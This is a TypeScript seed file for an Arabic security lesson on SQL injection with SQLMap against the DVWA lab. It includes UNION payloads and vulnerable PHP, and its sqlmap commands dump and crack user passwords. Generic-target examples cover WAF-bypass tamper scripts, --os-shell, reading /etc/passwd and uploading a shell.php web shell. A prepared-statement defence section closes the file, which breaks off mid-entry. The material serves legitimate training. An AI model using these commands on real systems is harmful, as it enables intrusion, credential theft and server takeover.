export interface LessonContentSeed {
  type: 'heading' | 'text' | 'code' | 'image' | 'link' | 'quote' | 'info' | 'deepdive'
  heading?: 'H2' | 'H3'
  content?: string
  code?: string
  language?: string
  imageUrl?: string
  linkUrl?: string
  linkText?: string
  order: number
}

export const SQLI_LESSON_MARKER = 'SQL Injection مع SQLMap على DVWA'
export const SQLI_DEEPDIVE_MARKER = 'UNION-Based SQL Injection'

const unionDeepDive = {
  badge: 'شرح تفاعلي مفصل',
  buttonLabel: 'ما هو UNION-Based SQL Injection؟',
  buttonHint: "اضغط لتفكيك ' UNION SELECT 1,2-- - خطوة بخطوة + أمثلة بصرية + اختبار سريع",
  title: 'فهم UNION-Based SQL Injection خطوة بخطوة',
  expression: "' UNION SELECT 1,2-- -",
  intro:
    'هذا التعبير هو مثال على UNION-Based SQL Injection، وهي تقنية تستغل إمكانية دمج نتائج استعلامين باستخدام UNION. خلينا نفككه خطوة بخطوة.',
  sections: [
    {
      title: '1. شرح أجزاء التعبير',
      items: [
        {
          kind: 'table',
          headers: ['الجزء', 'وظيفته'],
          rows: [
            ["'", 'محاولة إغلاق النص الحالي في SQL'],
            ['UNION', 'دمج نتائج استعلامين'],
            ['SELECT', 'استخراج قيم أو بيانات'],
            ['1,2', 'إرجاع عمودين تجريبيين'],
            ['--', 'بدء تعليق SQL في بعض قواعد البيانات'],
            ['-', 'مسافة أو محرف إضافي للتعامل مع صيغة التعليق'],
          ],
        },
      ],
    },
    {
      title: '2. كيف يعمل UNION؟',
      items: [
        { kind: 'text', text: 'لنفترض أن الموقع ينفّذ الاستعلام التالي:' },
        {
          kind: 'code',
          language: 'sql',
          label: 'الاستعلام الأصلي',
          code: `SELECT id, username
FROM users
WHERE username = '$username';`,
        },
        { kind: 'text', text: 'عندما تكون المدخلات غير محمية، قد يحاول شخص إدخال:' },
        {
          kind: 'code',
          language: 'sql',
          label: 'الإدخال (Payload)',
          code: `' UNION SELECT 1,2-- -`,
        },
        { kind: 'text', text: 'فتصبح الفكرة المنطقية للاستعلام:' },
        {
          kind: 'code',
          language: 'sql',
          label: 'الاستعلام بعد الحقن',
          code: `SELECT id, username
FROM users
WHERE username = ''

UNION

SELECT 1,2;`,
        },
        {
          kind: 'list',
          items: [
            'الاستعلام الأول يرجع عمودين.',
            'الاستعلام الثاني يرجع عمودين.',
            'UNION يدمج النتائج معاً.',
          ],
        },
        {
          kind: 'merge_tables',
          tables: [
            {
              title: 'الاستعلام الأول',
              headers: ['id', 'username'],
              rows: [
                ['1', 'ahmed'],
                ['2', 'ali'],
              ],
            },
            {
              title: 'الاستعلام الثاني',
              headers: ['1', '2'],
              rows: [['1', '2']],
            },
            {
              title: 'دمج النتائج بـ UNION',
              headers: ['id', 'username'],
              rows: [
                ['1', 'ahmed'],
                ['2', 'ali'],
                ['1', '2'],
              ],
              highlightLastRow: true,
            },
          ],
        },
      ],
    },
    {
      title: '3. لماذا نستخدم SELECT 1,2؟',
      items: [
        {
          kind: 'text',
          text: 'لأننا نحتاج إلى معرفة عدد الأعمدة التي يعيدها الاستعلام الأصلي.',
        },
        {
          kind: 'code',
          language: 'sql',
          label: 'أمثلة عدد الأعمدة',
          code: `SELECT 1;       -- يرجع عموداً واحداً
SELECT 1,2;     -- يرجع عمودين
SELECT 1,2,3;   -- يرجع ثلاثة أعمدة`,
        },
        {
          kind: 'callout',
          tone: 'warning',
          title: 'قاعدة مهمة',
          text: 'يجب أن يتساوى عدد الأعمدة في الاستعلامين عند استخدام UNION، ويجب أن تكون أنواع البيانات في الأعمدة المتقابلة متوافقة.',
        },
      ],
    },
    {
      title: '4. ماذا يحدث لو اختلف عدد الأعمدة؟',
      items: [
        {
          kind: 'code',
          language: 'sql',
          label: 'مثال خاطئ',
          code: `SELECT id, username
FROM users

UNION

SELECT 1,2,3;`,
        },
        {
          kind: 'callout',
          tone: 'danger',
          title: 'SQL Error',
          text: 'لأن الاستعلام الأول يرجع عمودين (id, username)، بينما الثاني يرجع ثلاثة أعمدة (1, 2, 3).',
        },
      ],
    },
  ],
  quiz: {
    title: '5. اختبار فهمك',
    question: 'إذا كان الاستعلام الأصلي التالي، فكم عدد القيم المطلوبة في استعلام UNION حتى يتوافق معه؟',
    code: `SELECT id, username, email
FROM users;`,
    language: 'sql',
    options: ['قيمة واحدة', 'قيمتان', 'ثلاث قيم', 'أربع قيم'],
    correctIndex: 2,
    explanation:
      'الاستعلام الأصلي يُرجع 3 أعمدة (id, username, email)، لذلك يجب أن يُرجع استعلام UNION أيضاً 3 قيم (مثل: UNION SELECT 1,2,3-- -) حتى لا يحدث SQL Error.',
  },
}

const blocks: Omit<LessonContentSeed, 'order'>[] = [
  // Intro & Legal Warning
  { type: 'heading', heading: 'H2', content: SQLI_LESSON_MARKER },
  {
    type: 'info',
    content:
      '⚠️ تنبيه قانوني مهم: هذا الدرس للأغراض التعليمية فقط على بيئات مختبرية قانونية (مثل DVWA). الاختراق بدون إذن مسبق جريمة يعاقب عليها القانون.',
  },

  // Part 1: Fundamentals
  { type: 'heading', heading: 'H2', content: 'الجزء الأول: المفاهيم الأساسية' },
  { type: 'heading', heading: 'H3', content: 'ما هو SQL Injection؟' },
  {
    type: 'text',
    content:
      'ثغرة SQL Injection (حقن SQL) تحدث عندما يتم تمرير مدخلات المستخدم مباشرة إلى استعلام قاعدة البيانات دون تصفية أو استخدام Prepared Statements، مما يسمح للمهاجم بتعديل منطق الاستعلام.',
  },
  {
    type: 'code',
    language: 'text',
    code: `┌─────────────────────────────────────────────────────────────────┐
│                     SQL INJECTION                               │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│   المستخدم ──► إدخال خبيث ──► التطبيق ──► قاعدة البيانات       │
│                                                                 │
│   بدلاً من: SELECT * FROM users WHERE id = '1'                  │
│   يصبح:    SELECT * FROM users WHERE id = '1' OR '1'='1'        │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘`,
  },
  { type: 'heading', heading: 'H3', content: 'أنواع SQL Injection' },
  {
    type: 'code',
    language: 'text',
    code: `┌────────────────────────────────────────────────────────────────┐
│                    أنواع SQL Injection                         │
├────────────────────┬───────────────────────────────────────────┤
│ In-Band SQLi       │ النتائج تظهر مباشرة في الصفحة             │
│   ├── Error-based  │ استغلال رسائل الخطأ                       │
│   └── Union-based  │ دمج استعلامات باستخدام UNION              │
├────────────────────┼───────────────────────────────────────────┤
│ Blind SQLi         │ لا تظهر نتائج مباشرة                      │
│   ├── Boolean      │ بناءً على True/False                      │
│   └── Time-based   │ بناءً على تأخير الاستجابة                 │
├────────────────────┼───────────────────────────────────────────┤
│ Out-of-Band SQLi   │ استخدام قنوات خارجية (DNS, HTTP)          │
└────────────────────┴───────────────────────────────────────────┘`,
  },

  // Part 2: SQLMap
  { type: 'heading', heading: 'H2', content: 'الجزء الثاني: أداة SQLMap' },
  {
    type: 'code',
    language: 'text',
    code: `┌─────────────────────────────────────────────────────────────────┐
│                        SQLMap                                   │
├─────────────────────────────────────────────────────────────────┤
│  • أداة مفتوحة المصدر لاختبار SQL Injection تلقائياً            │
│  • مكتوبة بلغة Python                                           │
│  • تدعم جميع أنواع قواعد البيانات الشائعة                       │
│  • تدعم جميع تقنيات SQL Injection                               │
│  • قادرة على استخراج البيانات، والوصول لنظام الملفات            │
└─────────────────────────────────────────────────────────────────┘`,
  },
  { type: 'heading', heading: 'H3', content: 'تثبيت وتحديث SQLMap' },
  {
    type: 'code',
    language: 'bash',
    code: `# على Kali Linux (مثبتة مسبقاً)
sqlmap --version

# التثبيت اليدوي
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap
python3 sqlmap.py --version

# على أي توزيعة Linux
sudo apt install sqlmap

# التحديث
sqlmap --update`,
  },
  { type: 'heading', heading: 'H3', content: 'البنية الأساسية للأمر' },
  {
    type: 'code',
    language: 'bash',
    code: `# البنية العامة
sqlmap -u "URL" [خيارات]

# مثال: عرض قواعد البيانات
sqlmap -u "http://target.com/page.php?id=1" --dbs`,
  },

  // Part 3: DVWA Setup
  { type: 'heading', heading: 'H2', content: 'الجزء الثالث: إعداد بيئة DVWA' },
  { type: 'heading', heading: 'H3', content: 'الخطوة 1: تشغيل DVWA' },
  {
    type: 'code',
    language: 'bash',
    code: `# باستخدام Docker (أسهل طريقة)
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa

# أو باستخدام XAMPP:
# انسخ مجلد DVWA إلى htdocs ثم افتح http://localhost/dvwa`,
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 2: إعداد قاعدة البيانات' },
  {
    type: 'code',
    language: 'text',
    code: `┌─────────────────────────────────────────────────────────────────┐
│ 1. افتح المتصفح: http://localhost/dvwa                          │
│ 2. سجل الدخول: admin / password                                 │
│ 3. اذهب إلى: DVWA Security                                      │
│ 4. اختر المستوى المطلوب (Low / Medium / High)                   │
│ 5. اذهب إلى: Setup/Reset DB                                     │
│ 6. اضغط: Create/Reset Database                                  │
└─────────────────────────────────────────────────────────────────┘`,
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 3: الحصول على Cookie' },
  {
    type: 'code',
    language: 'text',
    code: `الطريقة 1: من أدوات المطور (F12)
─────────────────────────────────
1. افتح DevTools (F12)
2. اذهب إلى Application > Cookies
3. انسخ قيمة PHPSESSID و security

الطريقة 2: باستخدام Burp Suite
──────────────────────────────
1. اضبط Proxy
2. التقط أي طلب
3. انسخ Cookie من الـ Headers`,
  },

  // Part 4: Low Level
  { type: 'heading', heading: 'H2', content: 'الجزء الرابع: المستوى المنخفض (Low)' },
  { type: 'heading', heading: 'H3', content: 'فهم الكود المصدري' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// الكود الضعيف - المستوى Low
if( isset( $_REQUEST[ 'id' ] ) ) {
    $id = $_REQUEST[ 'id' ];

    // لا يوجد أي تصفية أو حماية!
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    while( $row = mysqli_fetch_assoc( $result ) ) {
        $first = $row["first_name"];
        $last  = $row["last_name"];
        echo "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
    }
}
?>`,
  },
  { type: 'heading', heading: 'H3', content: 'نقاط الضعف في الكود' },
  {
    type: 'code',
    language: 'text',
    code: `┌─────────────────────────────────────────────────────────────────┐
│                    نقاط الضعف - Low Level                       │
├─────────────────────────────────────────────────────────────────┤
│ ❌ لا يوجد Input Validation                                     │
│ ❌ لا يوجد Prepared Statements                                  │
│ ❌ لا يوجد Escaping للمدخلات                                    │
│ ❌ الاستعلام يُبنى مباشرة من مدخلات المستخدم                    │
└─────────────────────────────────────────────────────────────────┘`,
  },
  { type: 'heading', heading: 'H3', content: 'الاختبار اليدوي أولاً' },
  {
    type: 'text',
    content:
      "1. اختبار أساسي — الإدخال: 1 ← النتيجة: تظهر بيانات المستخدم رقم 1 ✓\n2. اختبار الاقتباس — الإدخال: 1' ← النتيجة: خطأ SQL (دليل على وجود الثغرة) ✓\n3. اختبار Boolean — الإدخال: 1' OR '1'='1 ← النتيجة: تظهر جميع المستخدمين ✓\n4. اختبار UNION — الإدخال: 1' UNION SELECT 1,2-- - ← النتيجة: تظهر 1 و 2 ✓",
  },
  {
    type: 'deepdive',
    content: JSON.stringify(unionDeepDive),
  },
  { type: 'heading', heading: 'H3', content: 'هجوم SQLMap على Low — الخطوة 1: اكتشاف الثغرة' },
  {
    type: 'code',
    language: 'bash',
    code: `sqlmap -u "http://192.168.1.5/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=12a55a6f93f2d1ba0a2ee1f0d8b32c43;security=low" \\
       --batch`,
  },
  {
    type: 'code',
    language: 'text',
    code: `شرح الخيارات الأساسية:
┌──────────────────┬──────────────────────────────────────────────┐
│ -u               │ الرابط المستهدف مع البارامتر                 │
│ --cookie         │ ملفات الكوكيز للجلسة (مهم للمصادقة)          │
│ --batch          │ الإجابة التلقائية على جميع الأسئلة           │
│ --flush-session  │ تجاهل نتائج الجلسة المخزنة سابقاً            │
└──────────────────┴──────────────────────────────────────────────┘`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-detect.png',
    content: 'نتيجة اكتشاف الثغرة باستخدام SQLMap على المستوى Low',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 2: استخراج قواعد البيانات (--dbs)' },
  {
    type: 'code',
    language: 'bash',
    code: `# عرض جميع قواعد البيانات
sqlmap -u "http://192.168.1.5/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=12a55a6f93f2d1ba0a2ee1f0d8b32c43;security=low" \\
       --dbs

# مع مسح الجلسة السابقة
sqlmap -u "http://192.168.220.128/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=bd045709e04ece448011f761ba6b99ac;security=low" \\
       --flush-session --dbs`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-dbs.png',
    content: 'قواعد البيانات المستخرجة باستخدام خيار --dbs',
  },
  {
    type: 'info',
    content:
      'تسلسل تصعيد الهجوم بعد الحصول على اسم قاعدة البيانات: 1) --tables -D dvwa لعرض الجداول، 2) --columns -D dvwa -T users لعرض الأعمدة، 3) --dump -D dvwa -T users لسحب البيانات.',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 3: استخراج الجداول (--tables)' },
  {
    type: 'code',
    language: 'bash',
    code: `# عرض جداول قاعدة بيانات dvwa
sqlmap -u "http://192.168.220.131/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=2171d30dbc8af69a49ce76159dcae15b;security=low" \\
       --flush-session --tables -D dvwa --batch`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-tables.png',
    content: 'الجداول الموجودة داخل قاعدة بيانات dvwa',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 4: استخراج الأعمدة (--columns)' },
  {
    type: 'code',
    language: 'bash',
    code: `# عرض أعمدة جدول users
sqlmap -u "http://192.168.220.128/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=bd045709e04ece448011f761ba6b99ac;security=low" \\
       -D dvwa -T users --columns`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-columns.png',
    content: 'الأعمدة الموجودة داخل جدول users',
  },
  { type: 'heading', heading: 'H3', content: 'الخطوة 5: استخراج البيانات وكسر الهاش (--dump)' },
  {
    type: 'code',
    language: 'bash',
    code: `# استخراج أسماء المستخدمين وكلمات المرور
sqlmap -u "http://192.168.220.168/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \\
       --cookie="PHPSESSID=bd045709e04ece448011f761ba6b99ac;security=low" \\
       -D dvwa -T users -C user,password --dump`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-dump.png',
    content: 'استخراج أسماء المستخدمين وتجزئات كلمات المرور (Hashes)',
  },
  {
    type: 'text',
    content:
      'لفك الهاش وتحويله إلى كلمات مرور نصية، يمكن السماح لـ SQLMap باستخدام القاموس الافتراضي عبر الضغط على Enter عند ظهور السؤال التالي:',
  },
  {
    type: 'code',
    language: 'text',
    code: `default dictionary file '/usr/share/sqlmap/data/txt/wordlist.txt' (press Enter)`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-cracked.png',
    content: 'كشف كلمات المرور بعد فك الهاش باستخدام قاموس SQLMap',
  },
  { type: 'heading', heading: 'H3', content: 'أمر شامل للمستوى Low وكسر هاش فردي' },
  {
    type: 'code',
    language: 'bash',
    code: `# أمر واحد للحصول على كل شيء من جدول users
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=abc123; security=low" \\
       -D dvwa -T users --dump --batch --threads=5`,
  },
  {
    type: 'image',
    imageUrl: '/images/sqli/low-hash-crack.png',
    content: 'مثال لكسر هاش كلمة مرور بشكل فردي',
  },

  // Part 5: Medium Level
  { type: 'heading', heading: 'H2', content: 'الجزء الخامس: المستوى المتوسط (Medium)' },
  { type: 'heading', heading: 'H3', content: 'فهم الكود المصدري' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// الكود - المستوى Medium
if( isset( $_POST[ 'id' ] ) ) {
    $id = $_POST[ 'id' ];

    // محاولة حماية باستخدام mysqli_real_escape_string
    $id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);

    $query  = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    while( $row = mysqli_fetch_assoc( $result ) ) {
        $first = $row["first_name"];
        $last  = $row["last_name"];
        echo "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
    }
}
?>`,
  },
  { type: 'heading', heading: 'H3', content: 'الفروقات عن Low ولماذا لا تزال الثغرة موجودة؟' },
  {
    type: 'code',
    language: 'text',
    code: `┌─────────────────────────────────────────────────────────────────┐
│                 الفروقات - Medium Level                         │
├─────────────────────────────────────────────────────────────────┤
│ 📌 تغيير 1: استخدام POST بدلاً من GET                           │
│ 📌 تغيير 2: استخدام mysqli_real_escape_string                   │
│ 📌 تغيير 3: عدم وجود علامات اقتباس حول $id                      │
│ 📌 تغيير 4: استخدام قائمة منسدلة (dropdown)                     │
├─────────────────────────────────────────────────────────────────┤
│ ⚠️  لكن: الثغرة لا تزال موجودة لأن $id رقم بدون quotes!         │
└─────────────────────────────────────────────────────────────────┘`,
  },
  {
    type: 'code',
    language: 'sql',
    code: `-- الاستعلام:
SELECT first_name, last_name FROM users WHERE user_id = $id;

-- لا توجد علامات اقتباس حول $id، لذلك يمكن الحقن بدون إغلاق اقتباس:
-- إدخال: 1 OR 1=1
-- يصبح:  SELECT first_name, last_name FROM users WHERE user_id = 1 OR 1=1;`,
  },
  { type: 'heading', heading: 'H3', content: 'هجوم SQLMap على Medium باستخدام --data أو ملف Burp' },
  {
    type: 'code',
    language: 'bash',
    code: `# الطريقة 1: استخدام --data للـ POST
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="PHPSESSID=abc123; security=medium" \\
       --data="id=1&Submit=Submit" \\
       --dbs --batch

# الخطوة 2: استخراج الجداول
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="PHPSESSID=abc123; security=medium" \\
       --data="id=1&Submit=Submit" \\
       -D dvwa --tables --batch

# الخطوة 3: استخراج البيانات
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/" \\
       --cookie="PHPSESSID=abc123; security=medium" \\
       --data="id=1&Submit=Submit" \\
       -D dvwa -T users --dump --batch`,
  },
  {
    type: 'code',
    language: 'http',
    code: `# الطريقة 2: احفظ الطلب من Burp Suite في ملف request.txt ثم شغّله بـ -r
POST /dvwa/vulnerabilities/sqli/ HTTP/1.1
Host: localhost
Cookie: PHPSESSID=abc123; security=medium
Content-Type: application/x-www-form-urlencoded
Content-Length: 18

id=1&Submit=Submit`,
  },
  {
    type: 'code',
    language: 'bash',
    code: `sqlmap -r request.txt --dbs --batch`,
  },
  {
    type: 'info',
    content:
      'القوائم المنسدلة (Dropdowns) ليست حماية حقيقية! يمكن تجاوزها بتعديل الطلب عبر Burp Suite أو curl أو مباشرة باستخدام SQLMap. خيارات إضافية مفيدة: --data (بيانات POST)، -p (تحديد البارامتر)، --method (تحديد GET/POST).',
  },

  // Part 6: High Level
  { type: 'heading', heading: 'H2', content: 'الجزء السادس: المستوى العالي (High)' },
  { type: 'heading', heading: 'H3', content: 'فهم الكود المصدري وآلية العمل' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// الكود - المستوى High
if( isset( $_SESSION[ 'id' ] ) ) {
    $id = $_SESSION[ 'id' ];

    // استخدام LIMIT 1 للحد من النتائج
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);

    while( $row = mysqli_fetch_assoc( $result ) ) {
        $first = $row["first_name"];
        $last  = $row["last_name"];
        echo "<pre>ID: {$id}<br />First name: {$first}<br />Surname: {$last}</pre>";
    }
}
?>`,
  },
  {
    type: 'code',
    language: 'text',
    code: `الفروقات والتحدي في High Level:
• الإدخال في صفحة منفصلة (session-input.php) والعرض في الصفحة الرئيسية
• البيانات تُخزن في Session وتُقرأ لاحقاً
• يُستخدم LIMIT 1 للحد من عدد الصفوف المُرجَعة
• الحل في SQLMap: استخدام خيار --second-url لقراءة النتيجة من صفحة العرض`,
  },
  { type: 'heading', heading: 'H3', content: 'الهجوم باستخدام --second-url' },
  {
    type: 'code',
    language: 'bash',
    code: `# صفحة الإدخال: http://localhost/dvwa/vulnerabilities/sqli/session-input.php
# صفحة العرض:   http://localhost/dvwa/vulnerabilities/sqli/

# 1. الاكتشاف
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="PHPSESSID=abc123; security=high" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       --batch

# 2. استخراج قواعد البيانات
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="PHPSESSID=abc123; security=high" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       --dbs --batch

# 3. استخراج جدول users كاملاً
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/session-input.php" \\
       --cookie="PHPSESSID=abc123; security=high" \\
       --data="id=1&Submit=Submit" \\
       --second-url="http://localhost/dvwa/vulnerabilities/sqli/" \\
       -D dvwa -T users --dump --batch`,
  },
  {
    type: 'info',
    content:
      'يتجاوز SQLMap شرط LIMIT 1 تلقائياً باستخدام تعليقات SQL مثل: 1\' OR 1=1 -- - أو 1\' UNION SELECT user,password FROM users-- - لإلغاء ما بعد التعليق.',
  },

  // Part 7: Advanced SQLMap options
  { type: 'heading', heading: 'H2', content: 'الجزء السابع: خيارات SQLMap المتقدمة' },
  { type: 'heading', heading: 'H3', content: 'جدول الخيارات الشامل' },
  {
    type: 'code',
    language: 'text',
    code: `┌───────────────┬─────────────────────────────────────────────────────────┐
│ الفئة         │ الخيارات                                                │
├───────────────┼─────────────────────────────────────────────────────────┤
│ الهدف         │ -u URL          الرابط المستهدف                         │
│               │ -r FILE         ملف الطلب HTTP                          │
│               │ -g DORK         البحث عبر Google                        │
├───────────────┼─────────────────────────────────────────────────────────┤
│ الطلب         │ --cookie        ملفات الكوكيز                           │
│               │ --data          بيانات POST                             │
│               │ --headers       رؤوس HTTP إضافية                        │
│               │ --user-agent    تغيير User-Agent                        │
│               │ --referer       تحديد Referer                           │
├───────────────┼─────────────────────────────────────────────────────────┤
│ الحقن         │ -p PARAM        تحديد البارامتر للفحص                   │
│               │ --dbms          تحديد نوع قاعدة البيانات                │
│               │ --technique     تقنيات الحقن (B, E, U, S, T, Q)         │
│               │ --prefix/--suffix بادئة ولاحقة الحقن                    │
├───────────────┼─────────────────────────────────────────────────────────┤
│ الفحص         │ --level (1-5)   مستوى الفحص                             │
│               │ --risk (1-3)    مستوى المخاطرة                          │
│               │ --string / --not-string نص التحقق من True / False       │
├───────────────┼─────────────────────────────────────────────────────────┤
│ الاستخراج     │ --dbs / --tables / --columns / --dump / --dump-all      │
├───────────────┼─────────────────────────────────────────────────────────┤
│ النظام        │ --os-shell / --os-cmd / --file-read / --file-write      │
├───────────────┼─────────────────────────────────────────────────────────┤
│ الأداء        │ --threads / --batch / --flush-session / -v LEVEL (0-6)  │
└───────────────┴─────────────────────────────────────────────────────────┘`,
  },
  { type: 'heading', heading: 'H3', content: 'تقنيات الحقن (--technique)' },
  {
    type: 'code',
    language: 'text',
    code: `B : Boolean-based blind
E : Error-based
U : Union query-based
S : Stacked queries
T : Time-based blind
Q : Inline queries

مثال: --technique=BEU  (استخدام Boolean و Error و Union فقط)`,
  },
  { type: 'heading', heading: 'H3', content: 'أمثلة متقدمة' },
  {
    type: 'code',
    language: 'bash',
    code: `# 1. فحص شامل بمستوى ومخاطرة عالية
sqlmap -u "http://target.com/page.php?id=1" --level=5 --risk=3 --batch

# 2. تجاوز WAF
sqlmap -u "http://target.com/page.php?id=1" \\
       --tamper=space2comment,between,randomcase --random-agent --batch

# 3. تمرير الطلب عبر Proxy (Burp Suite)
sqlmap -u "http://target.com/page.php?id=1" --proxy="http://127.0.0.1:8080" --batch

# 4. محاولة الحصول على OS Shell أو تنفيذ أمر
sqlmap -u "http://target.com/page.php?id=1" --os-shell --batch
sqlmap -u "http://target.com/page.php?id=1" --os-cmd="whoami" --batch

# 5. قراءة ملف من الخادم
sqlmap -u "http://target.com/page.php?id=1" --file-read="/etc/passwd" --batch

# 6. رفع ملف إلى الخادم
sqlmap -u "http://target.com/page.php?id=1" \\
       --file-write="shell.php" --file-dest="/var/www/html/shell.php" --batch`,
  },

  // Part 8: Tamper Scripts
  { type: 'heading', heading: 'H2', content: 'الجزء الثامن: سكربتات Tamper' },
  {
    type: 'text',
    content:
      'سكربتات Tamper هي سكربتات Python تُعدّل الـ Payload قبل إرساله لتجاوز جدران الحماية (WAF) وأنظمة IDS/IPS وفلاتر المدخلات.',
  },
  {
    type: 'code',
    language: 'text',
    code: `┌─────────────────────────┬───────────────────────────────────────┐
│ السكربت                 │ الوظيفة                               │
├─────────────────────────┼───────────────────────────────────────┤
│ space2comment           │ استبدال المسافات بـ /**/              │
│ space2plus              │ استبدال المسافات بـ +                 │
│ space2randomblank       │ استبدال بأحرف بيضاء عشوائية           │
│ between                 │ استبدال > بـ NOT BETWEEN 0 AND        │
│ randomcase              │ تغيير عشوائي لحالة الأحرف             │
│ charencode              │ ترميز URL                             │
│ base64encode            │ ترميز Base64                          │
│ apostrophemask          │ استبدال ' بـ UTF-8                    │
│ equaltolike             │ استبدال = بـ LIKE                     │
│ greatest                │ استبدال > بـ GREATEST                 │
└─────────────────────────┴───────────────────────────────────────┘`,
  },
  {
    type: 'code',
    language: 'bash',
    code: `# استخدام سكربت واحد
sqlmap -u "http://target.com/page.php?id=1" --tamper=space2comment --batch

# استخدام عدة سكربتات معاً
sqlmap -u "http://target.com/page.php?id=1" \\
       --tamper=space2comment,between,randomcase --batch

# عرض جميع السكربتات المتاحة
ls /usr/share/sqlmap/tamper/`,
  },

  // Part 9: Full Scenarios
  { type: 'heading', heading: 'H2', content: 'الجزء التاسع: سيناريوهات عملية كاملة' },
  { type: 'heading', heading: 'H3', content: 'السيناريو 1: سكربت هجوم كامل على DVWA Low Level' },
  {
    type: 'code',
    language: 'bash',
    code: `#!/bin/bash
TARGET="http://localhost/dvwa/vulnerabilities/sqli/"
COOKIE="PHPSESSID=your_session_id; security=low"

echo "[*] الخطوة 1: اكتشاف الثغرة..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" --batch --output-dir="./output"

echo "[*] الخطوة 2: استخراج قواعد البيانات..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" --dbs --batch --output-dir="./output"

echo "[*] الخطوة 3: استخراج جداول dvwa..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" -D dvwa --tables --batch --output-dir="./output"

echo "[*] الخطوة 4: استخراج بيانات المستخدمين..."
sqlmap -u "\${TARGET}?id=1&Submit=Submit" --cookie="$COOKIE" -D dvwa -T users --dump --batch --output-dir="./output"

echo "[*] تم الانتهاء! راجع مجلد output"`,
  },
  { type: 'heading', heading: 'H3', content: 'السيناريو 2: تجاوز الحماية و السحب مع كسر الهاش' },
  {
    type: 'code',
    language: 'bash',
    code: `# فحص متقدم مع تجاوز WAF وتقليل السرعة لتفادي الحظر
sqlmap -u "http://target.com/vulnerable.php?id=1" \\
       --level=5 --risk=3 \\
       --tamper=space2comment,between,randomcase \\
       --random-agent --delay=1 --timeout=30 --retries=3 \\
       --threads=1 --technique=BEUST --batch --output-dir="./output"

# استخراج كلمات المرور مع محاولة كسر الهاش تلقائياً
sqlmap -u "http://localhost/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
       --cookie="PHPSESSID=abc123; security=low" \\
       -D dvwa -T users -C user,password --dump --batch --passwords`,
  },

  // Part 10: Troubleshooting
  { type: 'heading', heading: 'H2', content: 'الجزء العاشر: استكشاف الأخطاء' },
  {
    type: 'code',
    language: 'text',
    code: `المشكلة 1: "connection timed out"
الحل: تأكد من صحة الرابط واستخدم --timeout=60

المشكلة 2: "parameter does not appear to be injectable"
الحل: جرب --level=5 --risk=3

المشكلة 3: "target URL is not stable"
الحل: استخدم --string أو --not-string لتحديد الفرق بين True/False

المشكلة 4: "blocked by WAF"
الحل: استخدم --tamper وقلل --threads

المشكلة 5: "CSRF token detected"
الحل: استخدم --csrf-token أو --eval`,
  },
  {
    type: 'code',
    language: 'bash',
    code: `# فحص مفصل جداً
sqlmap -u "URL" -v 6 --batch

# تجاهل الجلسة السابقة
sqlmap -u "URL" --flush-session --batch

# اختبار الاتصال فقط
sqlmap -u "URL" --test-connection --batch

# عرض الـ Payloads المستخدمة
sqlmap -u "URL" -v 3 --batch`,
  },

  // Part 11: Defense
  { type: 'heading', heading: 'H2', content: 'الجزء الحادي عشر: الحماية من SQL Injection' },
  {
    type: 'code',
    language: 'php',
    code: `<?php
// ✅ الطريقة الصحيحة: Prepared Statements

// باستخدام PDO
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);

// باستخدام MySQLi
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id = ?");
$stmt->bind_param("i", $id);
$stmt->execute();
?>`,
  },
  {
    type: 'code',
    language: 'text',
